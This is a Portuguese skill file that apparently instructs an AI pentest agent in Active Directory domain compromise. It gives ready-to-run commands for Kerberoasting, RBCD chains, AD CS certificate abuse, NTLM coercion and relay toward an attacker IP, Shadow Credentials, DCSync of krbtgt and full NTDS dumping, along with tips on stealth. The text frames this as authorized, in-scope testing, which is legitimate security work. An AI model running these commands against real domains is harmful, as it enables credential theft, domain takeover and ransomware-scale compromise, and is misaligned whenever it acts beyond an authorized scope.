---
name: active-directory
description: Teste de domínio Active Directory / Kerberos cobrindo roasting, abuso de delegação, AD CS (ESC1-ESC17), coerção NTLM + relay, abuso de DACL e dumping de credenciais
license: Apache-2.0
metadata:
  author: anubis
  category: appsec
  origin: strix-agents/technologies/active_directory.md
---

# Active Directory

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Teste de domínio Active Directory / Kerberos cobrindo roasting, abuso de delegação, AD CS (ESC1-ESC17), coerção NTLM + relay, abuso de DACL e dumping de credenciais

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox Kali ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
O comprometimento de Active Directory quase sempre vem de má configuração, não de bug de corrupção de memória: uma conta de serviço roastable, uma flag de delegação, um template de certificado vulnerável ou uma ACL permissiva demais transforma um único usuário de domínio de baixo privilégio em Domain Admin. Quase todo passo exige credencial de domínio válida (ou um foothold para coagir alguma), e quase todo caminho termina em DCSync ou ticket forjado. Teste a camada de identidade - Kerberos, LDAP, NTLM, SMB, AD CS -, não o site de marketing na frente dela.

### Superfície de ataque

**Serviços centrais (por domain controller)**
- Kerberos (88/tcp+udp), LDAP/LDAPS (389/636), Global Catalog (3268/3269)
- SMB (445), RPC/DCE endpoint mapper (135) + portas dinâmicas altas, NetBIOS (137-139)
- DNS (53) - integrado ao AD, muitas vezes aceita atualização dinâmica (ADIDNS)
- WinRM (5985/5986), RDP (3389), MSSQL (1433) nos member servers
- AD CS: Certificate Authority + web enrollment (`/certsrv`, `/ADPolicyProvider_CEP_*`, ES/CES)

**Principals e objetos**
- Usuários, computadores (contas `$`), gMSA/sMSA, grupos, GPOs, OUs, trusts
- `servicePrincipalName`, flags de `userAccountControl`, `msDS-AllowedToDelegateTo`, `msDS-AllowedToActOnBehalfOfOtherIdentity`, `msDS-KeyCredentialLink`
- DACLs nos objetos (GenericAll/GenericWrite/WriteDacl/WriteOwner/AddSelf)

**Fronteiras de confiança**
- Intra-floresta (pai/filho), inter-floresta, externa, SID history
- `MachineAccountQuota` (padrão 10 → qualquer usuário consegue entrar com contas de computador)

### Reconhecimento

**Anônimo / pré-auth (sem credenciais)**
```
# Domain + naming context from LDAP rootDSE
nmap -Pn -p 389 --script ldap-rootdse <DC>
# SMB null session / signing / OS
nmap -Pn -p445 --script "smb-os-discovery,smb2-security-mode" <DC>
enum4linux-ng -A <DC>
# Username-less user enum via Kerberos pre-auth
kerbrute userenum -d <DOMAIN> --dc <DC> users.txt
```

**Enumeração autenticada (qualquer usuário válido)**
```
nxc ldap <DC> -u <USER> -p <PASS>                       # confirm creds + domain info
nxc smb <SUBNET> -u <USER> -p <PASS> --shares           # readable/writable shares
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --pass-pol
ldapdomaindump ldap://<DC> -u '<DOMAIN>\<USER>' -p <PASS>
```

**Grafo do BloodHound (o passo mais valioso de todos)**
```
bloodhound-ce-python -d <DOMAIN> -u <USER> -p <PASS> -c All -ns <DC_IP> --zip
# or, remote SharpHound-equivalent collector:
nxc ldap <DC> -u <USER> -p <PASS> --bloodhound --collection-method All --dns-server <DC_IP>
```
Importe no BloodHound (CE) e rode as queries prontas "Shortest paths to Domain Admins" / "Owned principals" antes de tocar em qualquer outra coisa.

### Vulnerabilidades-chave

#### Kerberos Roasting

**Kerberoasting** - qualquer usuário autenticado pede um service ticket (RC4/`$krb5tgs$23$`) para qualquer conta com SPN e quebra offline. O alvo são senhas de conta de serviço definidas por humano; contas de máquina normalmente não são quebráveis.
```
nxc ldap <DC> -u <USER> -p <PASS> --kerberoasting kerb.txt
# or impacket
GetUserSPNs.py -request -dc-ip <DC_IP> <DOMAIN>/<USER>:<PASS> -outputfile kerb.txt
hashcat -m 13100 kerb.txt wordlist.txt
```

**AS-REP Roasting** - contas com `DONT_REQ_PREAUTH` entregam um blob `$krb5asrep$23$` quebrável com *nenhuma* credencial, desde que o username seja conhecido.
```
GetNPUsers.py <DOMAIN>/ -usersfile users.txt -no-pass -dc-ip <DC_IP>
hashcat -m 18200 asrep.txt wordlist.txt
```

**Kerberoasting direcionado** - com GenericAll/GenericWrite sobre um usuário, adicione um SPN, faça o roast e depois remova.

#### Abuso de delegação

- **Unconstrained** (`TRUSTED_FOR_DELEGATION`) - comprometa o host, coaja um DC/DA a autenticar nele (PrinterBug/PetitPotam), capture o TGT deles do LSA e reutilize. Direto para DCSync.
- **Constrained** (`msDS-AllowedToDelegateTo`) - S4U2Self+S4U2Proxy para se passar por qualquer usuário no SPN listado; troque a classe de serviço do SPN (`cifs`/`host`/`ldap`) para ampliar o acesso.
- **RBCD** (`msDS-AllowedToActOnBehalfOfOtherIdentity`) - com acesso de escrita sobre um objeto de computador + `MachineAccountQuota>0`, crie um computador falso, configure RBCD e use S4U para obter um ticket de admin para aquele host.
```
# RBCD chain
addcomputer.py -computer-name FAKE$ -computer-pass P@ss <DOMAIN>/<USER>:<PASS>
rbcd.py -delegate-from FAKE$ -delegate-to TARGET$ -action write <DOMAIN>/<USER>:<PASS>
getST.py -spn cifs/target.<DOMAIN> -impersonate Administrator <DOMAIN>/FAKE$:P@ss
```

#### AD Certificate Services (ESC1-ESC17)

AD CS é o caminho moderno de maior rendimento - um template mal configurado promove usuário de baixo privilégio a DA e sobrevive a reset de senha. Enumere primeiro, o resto vem em seguida:
```
certipy find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC_IP> -vulnerable -stdout
```
- **ESC1** - template aceita SAN fornecida por quem se matricula + EKU de client-auth → peça um certificado como `administrator`:
  ```
  certipy req -u <USER>@<DOMAIN> -p <PASS> -ca <CA> -template <T> -upn administrator@<DOMAIN>
  certipy auth -pfx administrator.pfx -dc-ip <DC_IP>          # → NT hash / TGT
  ```
- **ESC8** - relay NTLM para o endpoint de web-enrollment da CA (coaja um DC, faça relay para `/certsrv`) → certificado do DC → DCSync.
- **Demais ESC** - ESC2/3 (any-purpose/enrollment-agent), ESC4 (DACL do template gravável → transforme em ESC1), ESC6 (`EDITF_ATTRIBUTESUBJECTALTNAME2` na CA), ESC7 (direitos de CA officer), ESC9/10 (mapeamento de certificado fraco), ESC11 (relay RPC), ESC13 (issuance-policy→grupo), ESC15 (app-policy em templates v1). `certipy find -vulnerable` sinaliza cada um.

#### Coerção e relay NTLM

Force uma máquina privilegiada a autenticar em você e faça relay dessa autenticação NTLM para um serviço que não exige signing/EPA (LDAP, AD CS, SMB).
```
# 1. Start the relay (LDAP → RBCD, or AD CS → cert)
ntlmrelayx.py -t ldap://<DC> --delegate-access --no-dump
ntlmrelayx.py -t http://<CA>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# 2. Coerce a target to authenticate
coercer coerce -u <USER> -p <PASS> -t <TARGET> -l <ATTACKER_IP>
PetitPotam.py -u <USER> -p <PASS> <ATTACKER_IP> <DC>          # MS-EFSR
printerbug.py <DOMAIN>/<USER>:<PASS>@<TARGET> <ATTACKER_IP>   # MS-RPRN
```
Envenenamento LLMNR/NBT-NS/mDNS com Responder captura hashes NetNTLMv2 no segmento de broadcast para quebra offline ou relay.

#### Abuso de DACL / objetos

A partir das edges do BloodHound:
- **GenericAll/GenericWrite** em um usuário → Kerberoast direcionado ou Shadow Credentials (`msDS-KeyCredentialLink` via Certipy/pywhisker → PKINIT → NT hash).
- **WriteDacl/WriteOwner** → conceda GenericAll a si mesmo e depois direitos de DCSync no objeto do domínio.
- **ForceChangePassword** → resete a senha do alvo.
- **AddMember** em grupo privilegiado → adicione a si mesmo.
- **Direitos de edição de GPO** → empurre uma scheduled task imediata / admin local para as OUs vinculadas.
```
# Shadow Credentials (no password reset needed, stealthier)
certipy shadow auto -u <USER>@<DOMAIN> -p <PASS> -account <TARGET> -dc-ip <DC_IP>
# bloodyAD for generic DACL edits
bloodyAD -u <USER> -p <PASS> -d <DOMAIN> --host <DC> add genericAll <TARGET_DN> <USER>
```

#### Acesso a credenciais e domínio total

- **DCSync** (com direitos de replicação - `DS-Replication-Get-Changes*`) despeja qualquer hash, inclusive `krbtgt`:
  ```
  secretsdump.py <DOMAIN>/<USER>:<PASS>@<DC> -just-dc-user krbtgt
  nxc smb <DC> -u <USER> -p <PASS> --ntds        # full NTDS.dit
  ```
- **Golden ticket** (hash de `krbtgt`) / **Silver ticket** (hash da conta de serviço) / **Diamond ticket** - forge TGTs/STs para persistência.
- **Pass-the-Hash / OverPass-the-Hash / Pass-the-Ticket** - reutilize hashes NT ou tickets Kerberos sem o plaintext.
- **LAPS / gMSA** - `ms-Mcs-AdmPwd` ou `msDS-ManagedPassword` legíveis entregam admin local / credenciais de serviço.

#### CVEs não autenticados conhecidos (dependentes de patch)

- **ZeroLogon** (CVE-2020-1472) - zera a conta de máquina do DC, DA instantâneo em DCs sem patch.
- **noPac** (CVE-2021-42278/42287) - spoofing de sAMAccountName → se passar pelo DC.
- **PrintNightmare** (CVE-2021-1675/34527), **PetitPotam** (MS-EFSR sem auth antes do KB5005413).
Confirme com checagem de versão/patch antes de disparar - esses são destrutivos.

### Técnicas avançadas

- **UnPAC-the-hash** - recupera o hash NT de um usuário a partir de autenticação PKINIT/certificado (o `auth` do Certipy imprime).
- **Cadeia de spoofing de sAMAccountName** (noPac) quando `MachineAccountQuota>0` e os DCs estão sem patch.
- **Injeção de SID history** entre trusts para escalar entre domínios/florestas.
- **Envenenamento de ADIDNS** - adicione wildcard/registros via LDAP autenticado para interceptar resolução de nomes.
- **Timeroast** - faça roast de senhas de conta de computador via NTP se o DC expõe MS-SNTP.

### Metodologia de teste

1. **Checagem de foothold** - Confirme que as credenciais funcionam (`nxc ldap/smb`) e anote os privilégios; anote `MachineAccountQuota` e a política de senha.
2. **BloodHound primeiro** - Colete + gere o grafo antes do trabalho manual; marque o principal do foothold como owned e leia os caminhos até DA.
3. **Coleta de credenciais de baixo ruído** - AS-REP roast (sem auth), Kerberoast, LAPS/gMSA legíveis, senhas de GPP no SYSVOL.
4. **Varredura de AD CS** - `certipy find -vulnerable`; costuma ser o caminho mais curto e independe do grafo do BloodHound.
5. **Edges de DACL** - Percorra cada edge do BloodHound de owned → alto valor; prefira Shadow Credentials a reset de senha (reversível, mais silencioso).
6. **Delegação** - Enumere unconstrained/constrained/RBCD; encadeie com coerção quando precisar de autenticação privilegiada.
7. **Coerção + relay** - Só onde signing/EPA está desligado; identifique primeiro o alvo do relay (LDAP/AD CS).
8. **Comprove o domínio total** - DCSync em `krbtgt` / um usuário alvo e pare. Não persista (golden ticket) em engajamento de cliente, a menos que esteja no escopo.

### Validação

1. Mostre a má configuração exata (SPN, flag de `userAccountControl`, flags de template, ACE, patch ausente) com a saída crua da ferramenta de enumeração.
2. Demonstre o privilégio obtido - senha de conta de serviço quebrada, certificado emitido autenticando como usuário privilegiado ou hash NT vindo do DCSync.
3. Entregue a cadeia completa: principal owned → edge/má configuração → passo de escalada → acesso resultante, com comandos e evidência em cada salto.
4. Amarre o impacto a uma identidade concreta (ex.: "usuário `svc-sql` → Domain Admins") em vez de um genérico "o AD está mal configurado".
5. Para coerção/relay, capture tanto a autenticação coagida quanto a ação relayada concluída com sucesso.

### Falsos positivos

- SPN Kerberoastable em **conta de máquina** - a senha é aleatória de 120 caracteres, efetivamente inquebrável; não é finding por si só.
- `certipy find` lista um template como vulnerável a ESC mas os direitos de enrollment excluem seu principal (confira os campos `Enrollment Rights` / `Requires Manager Approval`).
- Flags de delegação presentes, mas a conta está desabilitada ou o SPN alvo é inalcançável.
- O alvo do relay exige signing SMB/LDAP ou channel binding (EPA) - o relay falha; não é explorável.
- DCs totalmente atualizados - as checagens de ZeroLogon/noPac/PetitPotam reportam "not vulnerable".
- Share "gravável" que só expõe um caminho redirecionado/em quarentena sem conteúdo útil.

### Impacto

- Comprometimento do domínio inteiro (e muitas vezes da floresta): leitura/modificação de todos os objetos, credenciais e dados.
- Acesso persistente que sobrevive a patch via golden tickets, certificados forjados ou SID history.
- Movimento lateral para todo host ingressado no domínio (file servers, bancos, hypervisors).
- Raio de explosão de ransomware - DA é o pivô padrão para implantação em todo o domínio.

### Dicas de campo

1. BloodHound antes de força bruta - o grafo transforma horas de chute num caminho nomeado; sempre marque os nós owned.
2. Prefira AS-REP roasting e `certipy find` cedo - os dois são silenciosos e um não precisa de credencial.
3. Shadow Credentials > reset de senha quando você tem acesso de escrita: reversível, não bloqueia a conta, não precisa de plaintext.
4. Corrija clock skew antes de mexer com Kerberos: `sudo ntpdate <DC>` (ou `faketime`) - `KRB_AP_ERR_SKEW` mata operações de ticket.
5. Use FQDNs e aponte `/etc/resolv.conf` para o DC (ou `--dns-server`); Kerberos e referrals LDAP quebram com IP puro.
6. `nxc` (NetExec) é o sucessor do CrackMapExec - o CME está sem manutenção; use `nxc` e seus `--gen-relay-list`, `--bloodhound`, módulos `-M`.
7. Combine com as skills `nmap` (descoberta de serviço/porta) e `authentication_jwt` quando o domínio expõe SSO web (ADFS/SAML).

### Ferramentas

**Nenhuma das ferramentas de AD abaixo vem no sandbox por padrão** (a imagem é Kali-rolling mas instala só ferramentas de foco web). Instale o que a tarefa precisar - o sandbox tem `pipx`, `pip`, `go`, `git` e os repositórios apt do Kali. Teste de AD também exige **alcance de rede até o DC/subnet alvo**, que o sandbox padrão de alvo web normalmente não tem; confirme a conectividade antes.

```
# Python identity toolkit (impacket = GetUserSPNs/GetNPUsers/secretsdump/ntlmrelayx/getST/addcomputer/rbcd)
pipx install impacket
pipx install netexec            # nxc - CME successor: ldap/smb/winrm enum, roasting, bloodhound, ntds
pipx install certipy-ad         # AD CS enum + ESC1-ESC17 abuse, shadow credentials
pipx install bloodhound-ce      # bloodhound-ce-python collector (BloodHound CE ingestor)
pipx install coercer            # multi-protocol coercion (MS-EFSR/RPRN/DFSNM/FSRVP)
pipx install bloodyAD           # DACL / LDAP object edits over LDAP
pipx install ldapdomaindump     # LDAP dumper (bloodhound.py author)
go install github.com/ropnop/kerbrute@latest   # kerbrute (Go) - user enum / pre-auth brute

# Kali apt packages
sudo apt-get install -y smbclient ldap-utils krb5-user enum4linux-ng responder hashcat john
```

- **NetExec (`nxc`)** - canivete de enum/exec em smb/ldap/winrm/mssql; use para validar credenciais, caçar shares, `--kerberoasting`, `--bloodhound`, `--ntds`.
- **impacket** - as primitivas de ataque canônicas e scriptáveis (roasting, S4U, relay, secretsdump, forja de ticket).
- **Certipy** - AD CS: `find -vulnerable`, `req`, `auth`, `shadow`, relay; cobre todo o conjunto ESC1-ESC17.
- **BloodHound CE + coletor** - grafo de caminhos de ataque; a primeira coisa a rodar com qualquer credencial válida.
- **Responder / ntlmrelayx / Coercer / PetitPotam** - a cadeia envenenamento→coerção→relay (precisa de acesso L2 ou alvo coercível).
- **hashcat / john** - quebra offline dos blobs `$krb5tgs$`/`$krb5asrep$` obtidos (modos `13100` / `18200`).

Humanos costumam usar BloodHound com GUI e tooling C# no lado Windows (SharpHound, Rubeus, Certify, PowerView); dentro do sandbox prefira os equivalentes Python/Linux acima (`bloodhound-ce-python`, impacket, Certipy, `nxc`).

### Resumo

Comprometimento de AD é um problema de grafo: parta de uma credencial válida, mapeie caminhos com BloodHound e encadeie más configurações - contas roastable, flags de delegação, templates de certificado vulneráveis, coerção+relay e DACLs permissivas - até chegar em DCSync ou ticket forjado. É no plano de identidade (Kerberos/LDAP/NTLM/SMB/AD CS), não no perímetro, que os domínios caem.

## Evidência a capturar
- Trecho de código/configuração vulnerável com caminho e linha,
- Fluxo do input controlável até o sink,
- Requisição de validação dinâmica quando o alvo estiver acessível.

## Saída esperada
Findings de código com severidade, CVSS, CWE/OWASP, patch sugerido e evidência vinculada.
